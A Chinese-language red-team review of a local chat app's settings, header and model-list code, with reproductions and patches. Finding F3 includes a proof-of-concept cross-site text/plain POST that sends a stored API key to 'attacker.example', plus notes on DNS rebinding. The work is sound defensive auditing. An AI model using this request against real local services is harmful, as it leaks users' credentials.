# M7 红队审查：设置优先级 / 自定义请求头 / 模型列表

- 审查对象：`src/service/settings.js`、`src/providers/{auth,models,gateways,index,openai,anthropic,gemini}.js`、`src/service/chat.js`、`src/service/memory.js`、`src/server.js`、`src/server/app.js`、`tests/{m2,m7}.mjs`
- 审查方式：读代码 + 动手跑。所有反例都在 `%TEMP%` 下的独立探针脚本里跑过，没改 `src/`、`web/`、`tests/`、`package.json`
- 基线：`npm test` → **9 个套件 / 340 项全绿，exit 0**（m0 42、m1 71、m2 58、m3 38、m4 43、m5 28、m6 19、providers 14、m7 27）
- 结论时间：2026-11-15，Node v24.16.0，Windows 10

---

## 结论一句话：**有 3 处致命。这一轮要修的那个 bug，在真正发请求的那条路径上没修完。**

`runtimeSettings` 的「文件赢过环境变量」是对的，但它只在 `runtimeSettings(loadSettings(...))` 这条直路上成立。
真实对话走的是 `ChatService.runtime(chat)` —— 中间一次对象展开把 `explicit` 元信息抹掉了，于是判定退化成「值 != 默认值」。
**用户越是按默认值配（provider=openai / baseUrl=api.deepseek.com/v1 / model=deepseek-chat），越容易被环境变量静默顶掉。**

---

## 🔴 致命（不改就会出事）

### F1　`chat.runtime()` 丢掉 `explicit`，环境变量在真实对话路径上照样压过设置文件

**文件:行号**：`src/service/chat.js:95`（`const merged = { ...this.settings, ...(overrides ?? {}) };`）+ `src/service/chat.js:96`

**现象**：`loadSettings()` 把 `explicit` 挂在不可枚举的 `Symbol` 上（`settings.js:129-132`、`180-182`）。对象展开 `{ ...obj }` 只复制可枚举自有属性，`META` 当场丢失；`runtimeSettings(merged)` 里 `settingExplicit(merged)` 拿到空 Set（`settings.js:140-142`），`isProvided()` 只剩最后一行 `return v !== DEFAULT_SETTINGS[field]`（`settings.js:210`）在判断。于是「用户存过的值恰好等于默认值」被判成「用户没给过」，环境变量照旧覆盖。

**最小复现**（项目根目录直接跑）：

```powershell
node --input-type=module -e "import fs from 'node:fs';import os from 'node:os';import path from 'node:path';import {saveSettings,loadSettings,runtimeSettings} from './src/service/settings.js';import {openStore} from './src/store/index.js';import {Library} from './src/service/library.js';import {ChatService} from './src/service/chat.js';import {blankCard} from './src/core/card.js';const d=fs.mkdtempSync(path.join(os.tmpdir(),'r1-'));saveSettings({dataDir:d},{provider:'openai',baseUrl:'https://api.deepseek.com/v1',model:'deepseek-chat',apiKey:'sk-1'});process.env.CAVEDUCK_MODEL='env-wins';const st=openStore({file:path.join(d,'p.db')});const lib=new Library({store:st,dataDir:d});const svc=new ChatService({library:lib,dataDir:d});const c=svc.createChat({characterId:lib.create({name:'x',card:blankCard({name:'x'})}).id});console.log('文件 model = deepseek-chat');console.log('/api/settings 看到:',runtimeSettings(loadSettings({dataDir:d})).model);console.log('真正发请求用的  :',svc.runtime(c).model);lib.close();fs.rmSync(d,{recursive:true,force:true});delete process.env.CAVEDUCK_MODEL;"
```

实测输出：

```
文件 model = deepseek-chat
/api/settings 看到: deepseek-chat
真正发请求用的  : env-wins
```

同一份文件、同一时刻：设置页说 `deepseek-chat`（source=`file`），实际请求发的是 `env-wins`。`CAVEDUCK_BASE_URL` 一样（实测 `chat.runtime().baseUrl` 变成 `http://env-wins/v1`），`CAVEDUCK_API_KEY` 一样。

**影响面比想象的大 —— 四条路径共用一个函数**：

| 路径 | 调用点 |
|---|---|
| 发消息 | `chat.js:233` → `prepare()` → `chat.js:185` `this.runtime(chat)` |
| 重生成 | `chat.js:275` → `prepare()` |
| 续写 | `chat.js:296` → `prepare()` |
| 自动/手动记忆压缩 | `memory.js:147`、`memory.js:168` `this.chatService.runtime(chat)` |

**附带的分裂脑**：`ChatService.provider` getter（`chat.js:86`）走的是 `runtimeSettings(this.settings)`，meta 完整、判定正确；而 `settings.*` 参数来自 `runtime(chat)`，判定错误。两者会不一致 —— 实测 `svc.provider.id === 'openai'` 而 `svc.runtime(chat).provider === 'fake'`。`POST /api/chats/:id/prompt` 会把这份错误的 `provider` 报给前端（`app.js:384`），检查器面板上写 fake、实际请求发 openai。

**为什么现有测试没抓到**：`tests/m2.mjs:438` 那条「文件里存过的值赢过环境变量（曾经踩过的坑）」断言的是 `runtimeSettings(loadSettings({dataDir}))` —— 这条路径**从来没坏过**。真正的回归点在 `ChatService.runtime(chat)`，`tests/m2.mjs` 和 `tests/m7.mjs` 里一条都没测。

**建议修法**（`settings.js` 新增一个保留 meta 的合并函数，`chat.js` 改用它）：

```js
// src/service/settings.js 追加
/** 在保留 meta 的前提下合并覆盖项；会话级覆盖也算「用户给过」。 */
export function mergeSettings(base, overrides = {}) {
  const clean = Object.fromEntries(
    Object.entries(overrides ?? {}).filter(([, v]) => v !== undefined),
  );
  const merged = { ...base, ...clean };
  const explicit = settingExplicit(base);
  const sources = settingSources(base);
  for (const k of Object.keys(clean)) {
    explicit.add(k);
    sources[k] = 'chat';
  }
  return attachMeta(merged, { sources, explicit, notes: settingNotes(base) });
}
```

```js
// src/service/chat.js:90-97 改成
runtime(chat) {
  const overrides = chat?.settings
    ?? (typeof chat?.settings_json === 'string' ? JSON.parse(chat.settings_json || '{}') : {});
  return runtimeSettings(mergeSettings(this.settings, overrides ?? {}));
}
```

`isProvided` 的兜底顺序顺手也改掉，让它 fail-closed（同时也是 F1 的二次防线，见 S1）：

```js
// src/service/settings.js:203-211
function isProvided(loaded, field, explicit) {
  if (explicit.has(field)) return true;            // 文件/会话里存过 → 显式，env 不许填
  const v = loaded[field];
  if (v === undefined || v === null) return false;
  if (typeof v === 'string' && v.trim() === '') return false;
  if (typeof v === 'object' && !Array.isArray(v) && Object.keys(v).length === 0) return false;
  return v !== DEFAULT_SETTINGS[field];            // 没有 meta 时才退回值比较
}
```

**上面这段修法已经跑过验证**（把 `settings.js` 复制到 `%TEMP%` 加上 `mergeSettings` 再 import，没动仓库源码）：

```
[旧写法 {...base}]      model = env-wins | baseUrl = http://env-wins/v1
[mergeSettings 无覆盖]   model = deepseek-chat | baseUrl = https://api.deepseek.com/v1
[mergeSettings 有会话覆盖] model = chat-model | sources.model = chat
```

补一条真正打在痛处的回归测试：```js
// tests/m2.mjs 追加
await check('真实对话路径也守住文件（chat.runtime 不能丢 explicit）', () => {
  const dir = path.join(tmpRoot, 'settings-chat-path');
  fs.mkdirSync(dir, { recursive: true });
  saveSettings({ dataDir: dir }, { provider: 'openai', model: 'deepseek-chat', baseUrl: 'https://api.deepseek.com/v1' });
  const store = openStore({ file: path.join(dir, 'platform.db') });
  const lib = new Library({ store, dataDir: dir });
  const svc = new ChatService({ library: lib, dataDir: dir });
  const chat = svc.createChat({ characterId: lib.create({ name: 'x', card: blankCard({ name: 'x' }) }).id });
  process.env.CAVEDUCK_MODEL = 'env-model';
  process.env.CAVEDUCK_BASE_URL = 'http://env-wins/v1';
  try {
    const rt = svc.runtime(chat);
    assert.equal(rt.model, 'deepseek-chat');
    assert.equal(rt.baseUrl, 'https://api.deepseek.com/v1');
  } finally {
    delete process.env.CAVEDUCK_MODEL;
    delete process.env.CAVEDUCK_BASE_URL;
    lib.close();
  }
});
```

---

### F2　`--fake` 下点一次「保存」，`provider: 'fake'` 就被焊进 settings.json —— 原始事故的第二个入口

**文件:行号**：`src/service/settings.js:186`（`const cur = loadSettings({ dataDir, demo });`）+ `:188`（`const next = { ...cur, ...coerced };`）+ `:197`（`JSON.stringify(next)` 落盘）；触发方是 `web/app.js:1342`（前端每次保存都必带 `provider`）

**现象**：`saveSettings` 拿**带 demo 层**的 `loadSettings` 当基底，demo 造出来的 `provider: 'fake'` / `model: 'fake-echo'` 就跟着整份 `next` 一起写进了文件。写进去之后 `explicit` 里就有 `provider` 了 —— 从此 demo 层失效、普通启动也读到 fake，而 `demoMode: false`、`sources.provider: 'file'`、`notes: []`，界面**一个字的提示都不给**。

**最小复现**：

```powershell
node --input-type=module -e "import fs from 'node:fs';import os from 'node:os';import path from 'node:path';import {saveSettings,loadSettings} from './src/service/settings.js';const d=fs.mkdtempSync(path.join(os.tmpdir(),'r2-'));saveSettings({dataDir:d,demo:true},{temperature:1.2});console.log('demo 下只改温度后，文件里的 provider =',JSON.parse(fs.readFileSync(path.join(d,'settings.json'),'utf8')).provider);console.log('普通启动读到的 provider =',loadSettings({dataDir:d,demo:false}).provider);fs.rmSync(d,{recursive:true,force:true});"
```

实测输出：

```
demo 下只改温度后，文件里的 provider = fake
普通启动读到的 provider = fake
```

**端到端实测**（起 demo 实例 → PUT 一次 → 换成非 demo 实例读同一份 data）：

```
demo 启动 GET  : provider = fake | sources.provider = demo | demoMode = true
PUT 返回       : provider = fake | sources.provider = file
文件里现在写着  : "fake"
普通启动 GET   : provider = fake | sources.provider = file | demoMode = false | notes = []
  ↑ 用户从没选过 fake，但服务现在是假的，而且界面不给任何提示
```

这就是本轮要消灭的那个症状（「明明配好了，回话的还是本地假模型」），换了个入口又出现了。而且这次更难发现：`demoMode` 变成 `false`、`sources.provider` 变成 `file`、`notes` 空数组 —— 界面上原本那条「演示模式（--fake）」的提示消失了，用户看到的是一个「自己配好的」provider=fake。启动横幅（`server.js:28`）还会说「内置假模型（不联网）」，但那只在终端里一闪而过，而用户以为自己从没选过 fake。

**建议修法**：保存时的基底不能用 demo 层。

```js
// src/service/settings.js:185-187
export function saveSettings({ dataDir, demo = false }, patch = {}) {
  // 基底用「不带 demo 层」的读取结果：演示模式给的 provider=fake 只是运行时兜底，
  // 不该被任何一次保存焊进文件（否则下次普通启动还是假的，而且界面看不出来）。
  const cur = loadSettings({ dataDir, demo: false });
```

同时给「整份回写」加一条约束 —— 只写文件里本来就有 + 本次 patch 的键，别把默认值一起物化（现在第一次保存就把 17 个键全写进文件，`sources` 之后全变 `file`，`sources` 这个功能本身就没意义了）：

```js
// src/service/settings.js:185-200 整段替换
export function saveSettings({ dataDir, demo = false }, patch = {}) {
  // 基底用「不带 demo 层」的读取结果：演示模式给的 provider=fake 只是运行时兜底，
  // 不该被任何一次保存焊进文件（否则下次普通启动还是假的，而且界面看不出来）。
  const cur = loadSettings({ dataDir, demo: false });
  const coerced = coerce(patch);
  const next = { ...cur, ...coerced };
  const sources = { ...settingSources(cur) };
  const explicit = settingExplicit(cur);
  for (const k of Object.keys(coerced)) {
    sources[k] = 'file';
    explicit.add(k);                              // 存过就算显式，之后环境变量压不动它
  }
  fs.mkdirSync(dataDir, { recursive: true });
  const tmp = `${settingsPath(dataDir)}.tmp`;
  // 只落「文件里本来就有」+「本次改的」：别把默认值一起物化，
  // 否则第一次保存之后 sources 就全是 file，这个功能本身就没意义了
  const fromFile = new Set(Object.keys(sources).filter((k) => sources[k] === 'file'));
  const toWrite = Object.fromEntries(
    Object.entries(next).filter(([k]) => fromFile.has(k) || k in coerced),
  );
  fs.writeFileSync(tmp, JSON.stringify(toWrite, null, 2), 'utf8');
  fs.renameSync(tmp, settingsPath(dataDir));      // 原子写：断电也不会留下半个文件
  return attachMeta(next, { sources, explicit, notes: settingNotes(cur) });
}
```

**这段修法也已经跑过验证**（同样是把 `settings.js` 复制到 `%TEMP%` 打补丁再 import）：

```
[只加 demo:false，不改回写]
  demo 下只改温度，文件里的 provider = "openai"      ← 不再焊 fake，但默认值仍被物化
  普通启动读到的 provider = openai
  demo 启动仍走假模型吗  = openai (应为 fake)         ← demo 模式被一次保存关掉了

[两处一起改]
  文件内容 = { "temperature": 1.2 }                  ← 只落真正改过的键
  demo 启动 provider = fake | sources = demo         ← demo 层还在
  普通启动 provider = openai
  之后显式存 openai → 普通启动 = openai | demo 启动 = openai
  文件内容 = { "provider": "openai", "baseUrl": "https://api.deepseek.com/v1", "temperature": 1.2, "apiKey": "sk-1" }
```

也就是说：**只改 `demo: false` 能堵住致命，但会把 demo 模式一次性关掉；两处一起改才是想要的行为**。

---

### F3　`/api/models` 把已存的 apiKey 附到**调用方指定的任意 baseUrl** 上，一次请求、不落盘、不留痕

**文件:行号**：`src/server/app.js:280-284`（`baseUrl` 来自 body；`const apiKey = draftKey || stored.apiKey || '';`）+ `:298`（把 `auth: 'stored-key'` 明示给调用方）

**现象**：`/api/models` 允许 body 覆盖 `baseUrl`，然后把**设置文件里存的 key** 原样当 `Authorization` 头发过去，全程不校验目标是不是原来那家、不看 `Origin`、不看 `Host`、不看 `content-type`。

**最小复现**（`%TEMP%\caveduck-probe\probe5.mjs` 的 E2 段，已实跑）：

```js
// 1) 先存一个 key
await fetch(`${url}/api/settings`, { method:'PUT', headers:{'content-type':'application/json'},
  body: JSON.stringify({ provider:'openai', baseUrl:'https://api.deepseek.com/v1', apiKey:'sk-VICTIM-KEY-9999' }) });
// 2) 只给 baseUrl，不给 apiKey —— 服务端会把存着的 key 带过去
await fetch(`${url}/api/models`, { method:'POST',
  headers:{'content-type':'text/plain;charset=UTF-8'},          // 简单请求，浏览器不预检
  body: JSON.stringify({ baseUrl: 'http://attacker.example/v1' }) });
```

实测输出：

```
text/plain POST 被接受: HTTP 200 （服务端不看 content-type）
被带走的 key           : Bearer sk-VICTIM-KEY-9999
OPTIONS /api/models    : HTTP 405 | 有 access-control-* 吗: false
```

**诚实边界**：同等能力在改动前也能拼出来 —— `PUT /api/settings` 把 `baseUrl` 改成攻击者的，再发一条聊天消息，key 一样会出去。所以这**不是全新攻击面**。`/api/models` 新增的危害在于：`body.baseUrl` 是**一次性草稿**，不写文件、`settings.json` 看不出任何变化、界面上没有任何痕迹，`usedStoredKey: true` 还明示「这次带的是你存的那把 key」。用户事后排查时，设置页显示的仍是 `api.deepseek.com`。

浏览器侧两条路都通：`text/plain` 是 CORS 简单请求、不预检，而 `readJson`（`app.js:85-93`）根本不看 `content-type`；DNS rebinding 更彻底 —— 页面同源，连预检这一步都没有。

**为什么这条要按致命算**：`data/settings.json` 里存的是**明文真 key**（本机这份就在，`.gitignore` 只保证它不入库，不保证它不出机器）。配合 F3，一次跨站 POST 就能把一把真实可用的云端 API key 送到攻击者手上，且事后设置页看不出任何异常。

**建议修法**（三道闸，都在 `app.js` 的 `/api/*` 入口加）：

```js
// src/server/app.js，路由分发之前
const LOCAL_ORIGIN_RE = /^https?:\/\/(127\.0\.0\.1|localhost|\[::1\])(:\d+)?$/i;
const LOCAL_HOST_RE = /^(127\.0\.0\.1|localhost|\[::1\])(:\d+)?$/i;

// 1) 只收 application/json：挡掉「text/plain 免预检」这一类跨站写入
if (method !== 'GET' && method !== 'HEAD' && pathname.startsWith('/api/')
    && !/^application\/json\b/i.test(String(req.headers['content-type'] ?? ''))) {
  return sendError(res, 415, '只接受 application/json');
}
// 2) 拒绝跨站来源
const origin = req.headers.origin;
if (origin && !LOCAL_ORIGIN_RE.test(origin)) return sendError(res, 403, '跨站请求被拒绝');
// 3) 拒绝非本机 Host（DNS rebinding）
if (!LOCAL_HOST_RE.test(String(req.headers.host ?? ''))) return sendError(res, 403, 'Host 不在白名单');
```

```js
// src/server/app.js:280-284 —— 目标换了家就别带已存的 key
const sameOrigin = (a, b) => { try { return new URL(a).origin === new URL(b).origin; } catch { return false; } };
const apiKey = draftKey || (sameOrigin(baseUrl, stored.baseUrl) ? stored.apiKey : '');
```

第 3 条尤其重要：这是唯一能挡住 DNS rebinding 的一道。`docs/02-plan.md` 里「本地单用户服务，不做鉴权」的选型可以保留，但**「不做鉴权」不等于「不做来源校验」**—— 前者是用户模型，后者是浏览器安全模型。

注意：`HOST` 环境变量允许改绑定地址（`src/server.js:18`）。如果作者想保留「用手机连同一个局域网」的用法，第 3 条的白名单要跟着 `host` 走（把当前绑定地址也加进去），否则一开就是 403。这一点需要作者确认要不要支持。

---

## 🟡 严重（能跑但脆弱）

### S1　`isProvided` 把「用户显式清空」当成「用户没填」，环境变量又把值塞回来

**文件:行号**：`src/service/settings.js:203-211`（空值判断在 `explicit.has` 之前）+ `:226`（`if (!force && isProvided(...)) continue;`）

**现象**：用户在界面上清空所有请求头（`headers: {}`）或点「清除 key」（`apiKey: ''`），值确实存进了文件、`explicit` 里也记着 —— 但 `isProvided` 先撞上「空对象/空串 → return false」，环境变量照样填回来。这与 `settings.js:177-178` 那条注释（「文件里存了空请求头 = 显式清空，别让它退回默认值」）的意图直接矛盾。

**最小复现**：

```powershell
node --input-type=module -e "import fs from 'node:fs';import os from 'node:os';import path from 'node:path';import {saveSettings,loadSettings,runtimeSettings} from './src/service/settings.js';const d=fs.mkdtempSync(path.join(os.tmpdir(),'r3-'));saveSettings({dataDir:d},{apiKey:'k',headers:{'x-opencode-session':'old'}});saveSettings({dataDir:d},{headers:{}});const env={CAVEDUCK_HEADERS:JSON.stringify({authorization:'Bearer LEAK'})};console.log('用户清空后 headers =',JSON.stringify(runtimeSettings(loadSettings({dataDir:d}),{env}).headers));fs.rmSync(d,{recursive:true,force:true});"
```

实测：`用户清空后 headers = {"authorization":"Bearer LEAK"}`

apiKey 同样：文件里 `apiKey: ""`、`explicit` 有 apiKey，过一遍 env 后 `apiKey = "sk-FROM-ENV"`、`sources.apiKey = env:CAVEDUCK_API_KEY`。用户「点清除」这个动作被无声撤销。

**修法**：见 F1 里给出的 `isProvided` 版本 —— `explicit.has(field)` 提到最前面。

---

### S2　`HEADER_VALUE_RE` 放行 U+0100 以上的字符，能存进文件，但每次请求都会炸在 fetch 里

**文件:行号**：`src/service/settings.js:63`（`const HEADER_VALUE_RE = /^[\t\x20-\x7e\u00a0-\uffff]*$/;`）

**现象**：这个正则允许到 `\uffff`，但 HTTP 头的值最终要变成 ByteString（≤ 0xFF）。中文/全角字符/U+2028 都能通过校验、写进 settings.json，然后在 `fetch` 里抛 `Cannot convert argument to a ByteString because the character at index 0 has a value of 65366...`。用户看到的是「连不上 http://…：Cannot convert argument to a ByteString」，完全读不懂，而且**文件已经被污染了**，之后每次聊天/每次拉列表都失败，只能手工去改 JSON。

**最小复现**（`probe4.mjs` S3 段，已实跑）：

```powershell
node --input-type=module -e "import {normalizeHeaders} from './src/service/settings.js';import {listOpenAI} from './src/providers/models.js';console.log(normalizeHeaders({'x-test':'ｖａｌｕｅ'}));await listOpenAI({baseUrl:'http://127.0.0.1:1/v1',apiKey:'k',headers:normalizeHeaders({'x-test':'ｖａｌｕｅ'}),timeoutMs:2000}).catch(e=>console.log(e.name+': '+e.message));"
```

实测输出：

```
{ 'x-test': 'ｖａｌｕｅ' }
ProviderError: 连不上 http://127.0.0.1:1/v1/models：Cannot convert argument to a ByteString because the character at index 0 has a value of 65366 which is greater than 255.
```

对照：`U+2028` 同样通过校验（值里带一个字面的行分隔符，`JSON.stringify` 打印出来会显示成断行），`\t` 正常放行，`\x7f`（DEL）被拦下。

**修法**：把值域收到 ByteString 范围，并且给用户看得懂的话。

```js
// src/service/settings.js:63
// 值只能落在 ByteString 里（\t、可见 ASCII、Latin-1 补充区），否则 fetch 会在发请求时抛 ByteString 错
const HEADER_VALUE_RE = /^[\t\x20-\x7e\u00a0-\u00ff]*$/;
```

```js
// 报错文案顺手改掉（settings.js:93）
if (!HEADER_VALUE_RE.test(value)) {
  throw new SettingsError(
    `请求头 ${key} 的值里有不支持的字符（只能是可见 ASCII 或 Latin-1，中文/全角字符请换掉）`,
  );
}
```

---

### S3　Gemini 的 key 同时出现在 URL 查询参数和 `x-goog-api-key` 头里

**文件:行号**：`src/providers/gemini.js:57`（`const keyQuery = apiKey && !hasAuthHeader(headers) ? ...`）+ `:73-78`（`buildHeaders({ provider: 'gemini', apiKey, ... })` 又加一次头）；`src/providers/models.js:88` + `:90` 同一个形状

**现象**：注释（`gemini.js:56`）写的是「自定义头里已经有鉴权时就走头，别再往 URL 里塞一个空 key」，但代码只处理了「用户自定义头有鉴权」这一半。用户没配自定义头、只填了 key 时，`keyQuery` 加 `?key=`，`buildHeaders` 又因为 `!hasAuthHeader(lower) && apiKey` 加 `x-goog-api-key` —— 同一把 key 发两遍，其中一遍在 URL 里（会被网关、代理、`ngrok`、Cloudflare 日志原样记下来）。

任务描述里问的「gemini 的 key 查询参数与 header 是否会同时出现」——**答案是会，实测确认**。

**最小复现**：

```powershell
node --input-type=module -e "import {streamChat} from './src/providers/gemini.js';let cap;const r={ok:true,status:200,body:new ReadableStream({start(c){c.close()}}),text:async()=>''};for await(const _ of streamChat({baseUrl:'http://g/v1beta',apiKey:'g-key',model:'m',messages:[{role:'user',content:'hi'}],fetchImpl:async(u,i)=>{cap={u,h:i.headers};return r}})){}console.log('URL:',cap.u);console.log('header x-goog-api-key:',cap.h['x-goog-api-key']);"
```

实测输出：

```
URL: http://g/v1beta/models/m:streamGenerateContent?alt=sse&key=g-key
header x-goog-api-key: g-key
```

`complete()` 和 `listGemini()` 一样（`complete URL : http://g/v1beta/models/m:generateContent?key=g-key | headers: {...,"x-goog-api-key":"g-key"}`）。

**修法**：统一走头，不再往 URL 里塞 key（Google v1beta 全端点都认 `x-goog-api-key`）。

```js
// src/providers/gemini.js:55-58（streamChat）
const base = String(baseUrl).replace(/\/+$/, '');
// 只用 x-goog-api-key 头：URL 里的 key 会被代理/日志原样记下来
const url = `${base}/models/${encodeURIComponent(model)}:streamGenerateContent?alt=sse`;
```

```js
// src/providers/gemini.js:156-158（complete）
const base = String(baseUrl).replace(/\/+$/, '');
const url = `${base}/models/${encodeURIComponent(model)}:generateContent`;
```

```js
// src/providers/models.js:87-91（listGemini）
export async function listGemini({ baseUrl, apiKey, headers, fetchImpl, timeoutMs } = {}) {
  const url = `${trim(baseUrl)}/models`;
  const auth = authHeaders('gemini', apiKey, headers);   // buildHeaders 已经会放 x-goog-api-key
  const json = await getJson(url, { headers: auth, fetchImpl, timeoutMs });
```

`tests/m7.mjs:146` 的 `assert.match(captured, /\/models\?key=g-key$/)` 要一起改。

---

### S4　`body` 是 JSON `null` 时，`PUT /api/settings` 与 `POST /api/models` 都打成 500 并把内部报错原样吐给前端

**文件:行号**：`src/server/app.js:268`（`patch.apiKey`）、`src/server/app.js:278`（`body.provider`）

**现象**：`readJson` 返回 `JSON.parse('null') === null`，`saveSettings` 的默认参数 `patch = {}` 只对 `undefined` 生效、不管 `null`，于是 `patch.apiKey` 直接 TypeError。`app.js:448` 把 `err.message` 原样返回给客户端。

**最小复现**（服务起来后）：

```powershell
node --input-type=module -e "const B='http://127.0.0.1:8787';const h={'content-type':'application/json'};for(const [m,p,b] of [['PUT','/api/settings','null'],['POST','/api/models','null'],['POST','/api/models',JSON.stringify({provider:'nope'})]]){const r=await fetch(B+p,{method:m,headers:h,body:b});console.log(m,p,'body='+b,'→ HTTP',r.status,JSON.stringify(await r.json()).slice(0,110));}"
```

实测输出：

```
PUT /api/settings body=null → HTTP 500 {"error":"Cannot read properties of null (reading 'apiKey')"}
POST /api/models body=null → HTTP 500 {"error":"Cannot read properties of null (reading 'provider')"}
POST /api/models body={"provider":"nope"} → HTTP 502 {"error":"拉取失败：未知 provider：nope（支持：openai / anthropic / gemini / fake）",...}
[500] POST /api/models TypeError: Cannot read properties of null (reading 'provider')
    at Server.<anonymous> (src/server/app.js:278:38)
```

**修法**：入口统一收口。

```js
// src/server/app.js:85-93 之后加一个只给设置/模型用的读取器
async function readJsonObject(req) {
  const body = await readJson(req);
  if (body === null || typeof body !== 'object' || Array.isArray(body)) {
    throw Object.assign(new Error('请求体要是一个 JSON 对象'), { status: 400 });
  }
  return body;
}
```

`app.js:266`、`:276` 换成 `await readJsonObject(req)`。

---

### S5　`/api/models` 把所有失败都报 502，客户端错误（未知 provider）也成了「网关坏」

**文件:行号**：`src/server/app.js:301`（`err instanceof SettingsError ? 400 : 502`）+ `src/providers/index.js:60`（`getProvider` 抛的 `ProviderError` 没带 status）

**现象**：`provider=nope` 是调用方参数错，应该 400；现在是 502，前端只能笼统提示「拉取失败」。

**最小复现**：

```powershell
node --input-type=module -e "const r=await fetch('http://127.0.0.1:8787/api/models',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({provider:'nope'})});console.log('HTTP',r.status,JSON.stringify(await r.json()));"
```

实测：`HTTP 502 {"error":"拉取失败：未知 provider：nope（支持：openai / anthropic / gemini / fake）",...}`

**修法**：

```js
// src/providers/index.js:60
if (!p) throw new ProviderError(`未知 provider：${id}（支持：${Object.keys(PROVIDERS).join(' / ')}）`, { status: 400 });
```

```js
// src/server/app.js:300-304
} catch (err) {
  const status = err instanceof SettingsError ? 400
    : (err?.status >= 400 && err?.status < 600) ? err.status
    : 502;
  return sendError(res, status, `拉取失败：${err?.message ?? err}`, { provider, baseUrl });
}
```

---

### S6　`coerce` 对 `provider` 不做任何校验，空串/错字能存进文件，之后每次聊天都失败而界面显示「已保存」

**文件:行号**：`src/service/settings.js:109`（`if (patch.provider !== undefined) out.provider = String(patch.provider).trim();`）

**现象**：`provider: 'nope'` 或 `provider: ''` 都会被原样接受、原子写进文件。之后 `getProvider()` 抛错，但 `PUT /api/settings` 早就返回 200 `saved: true` 了。`provider: ''` 更隐蔽 —— `isProvided` 判成「没填」，环境变量又没设，就一直是空串。

**最小复现**：

```powershell
node --input-type=module -e "import fs from 'node:fs';import os from 'node:os';import path from 'node:path';import {saveSettings,loadSettings} from './src/service/settings.js';const d=fs.mkdtempSync(path.join(os.tmpdir(),'r6-'));saveSettings({dataDir:d},{provider:'',apiKey:'k'});console.log('文件 provider =',JSON.stringify(loadSettings({dataDir:d}).provider));fs.rmSync(d,{recursive:true,force:true});"
```

实测：`文件 provider = ""`。接着任何一次发送都会得到 SSE `error` 事件 `未知 provider：（支持：openai / anthropic / gemini / fake）`。

**修法**：

```js
// src/service/settings.js:39 附近
const KNOWN_PROVIDERS = new Set(['openai', 'anthropic', 'gemini', 'fake']);
```

```js
// src/service/settings.js:109
if (patch.provider !== undefined) {
  const p = String(patch.provider).trim().toLowerCase();
  if (!KNOWN_PROVIDERS.has(p)) throw new SettingsError(`未知 provider：${p || '(空)'}`);
  out.provider = p;
}
```

（不要为了复用去 `import { PROVIDERS } from '../providers/index.js'` —— 那会把 settings 层和 provider 层绑在一起，`models.js:12` 那条「没有循环依赖」的注释就是靠这层隔离成立的。常量复制一份更稳。）

---

### S7　`models.js` 的错误文案在说谎：超时说成「地址填错」，20s 写死

**文件:行号**：`src/providers/models.js:37`（`拉取模型列表超时（20s）`）、`:40`（`res.text().catch(() => '')`）、`:52`（`返回的不是 JSON（地址可能填错了…）`）

**现象**：

1. `timeoutMs` 是可传参数，文案却写死「20s」。传 400ms 时用户看到「超时（20s）」而实际 427ms 就返回了。
2. `res.text()` 吞掉所有错误。**上游 200 + 半截 JSON 然后挂住**时（很常见的坏网关），`text` 变成 `''`，`JSON.parse('')` 失败 → 报「返回的不是 JSON（地址可能填错了，或者需要先过一层代理）」。用户被引导去改地址，实际是网关挂住了。

**最小复现**（`probe3.mjs` T2 段，已实跑；本地起一个 `writeHead(200)` + `write('{"data":[')` 然后不 `end()` 的服务器）：

```
T2  body 阶段挂住（200 + 半截 JSON）：超时后是什么错误
耗时 417ms  status=0  message="返回的不是 JSON（地址可能填错了，或者需要先过一层代理）"
```

**修法**：

```js
// src/providers/models.js:31-54
async function getJson(url, { headers, fetchImpl = globalThis.fetch, timeoutMs = 20_000 } = {}) {
  const timeout = timeoutMs > 0 ? AbortSignal.timeout(timeoutMs) : null;
  const secs = Math.round(timeoutMs / 1000);
  let res;
  try {
    res = await fetchImpl(url, { method: 'GET', headers: { accept: 'application/json', ...headers }, signal: timeout });
  } catch (err) {
    if (err?.name === 'TimeoutError' || err?.name === 'AbortError') {
      throw new ProviderError(`拉取模型列表超时（${secs}s，${url}）`, { status: 0 });
    }
    throw new ProviderError(`连不上 ${url}：${err.message}`, { status: 0 });
  }

  let text = '';
  try {
    text = await res.text();
  } catch (err) {
    if (err?.name === 'TimeoutError' || err?.name === 'AbortError') {
      throw new ProviderError(`拉取模型列表超时（${secs}s）：网关接了连接但没把响应发完（${url}）`, { status: 0 });
    }
    throw new ProviderError(`读取响应失败（${url}）：${err?.message ?? err}`, { status: 0 });
  }

  if (!res.ok) {
    let detail = text.slice(0, 400);
    try {
      const j = JSON.parse(text);
      detail = j?.error?.message ?? j?.message ?? detail;
    } catch { /* 原样 */ }
    throw new ProviderError(`HTTP ${res.status}：${detail}`, { status: res.status, body: text });
  }

  try {
    return JSON.parse(text);
  } catch {
    const head = text.slice(0, 120).replace(/\s+/g, ' ');
    throw new ProviderError(
      `返回的不是 JSON（前 120 字：${head || '(空响应)'}）—— 地址可能填错，或网关要求先过一层代理`,
      { body: text.slice(0, 200) },
    );
  }
}
```

---

### S8　测试盲区：回归测试打在没坏的那条路上，真正出事的路径一条没测

**文件:行号**：`tests/m2.mjs:438`（`runtimeSettings(loadSettings({ dataDir: dir }))`）、`tests/m2.mjs:442-443`（`process.env` 写在断言之前、`delete` 写在断言之后）、`tests/m7.mjs:265-297`（端到端只测了「不带任何环境变量」的情况）

漏掉的「用户能看见」的断言，按危害排：

| # | 没测的行为 | 对应 |
|---|---|---|
| 1 | `ChatService.runtime(chat)` / `svc.send()` 在有 `CAVEDUCK_*` 环境变量时仍然用文件值 | F1 |
| 2 | demo 模式下保存任意字段，文件里的 `provider` 不应变成 `fake`；换非 demo 启动读同一份 data 仍是 openai | F2 |
| 3 | 清空 headers 后，`CAVEDUCK_HEADERS` 不应把它填回来；点「清除 key」同理 | S1 |
| 4 | `provider: 'nope'` / `provider: ''` 保存应 400 | S6 |
| 5 | `/api/models` 在 provider 不存在时应 400（不是 502） | S5 |
| 6 | `/api/models` 在 `body === null` 时应 400（不是 500） | S4 |
| 7 | 上游返回 HTML / 200+半截 JSON 时的错误文案 | S7 |
| 8 | `normalizeHeaders` 应拦下 U+0100 以上的字符 | S2 |
| 9 | Gemini 只发一份 key | S3 |

另外 `tests/m2.mjs:442-443` 的 `process.env` 写在断言之前 —— 断言一抛，`delete` 那两行就跳过了，后面所有用例都带着 `CAVEDUCK_PROVIDER=fake` 跑。用 `try/finally` 包起来。

---

## 🔵 存疑（需作者澄清 / 现在打不到但埋着）

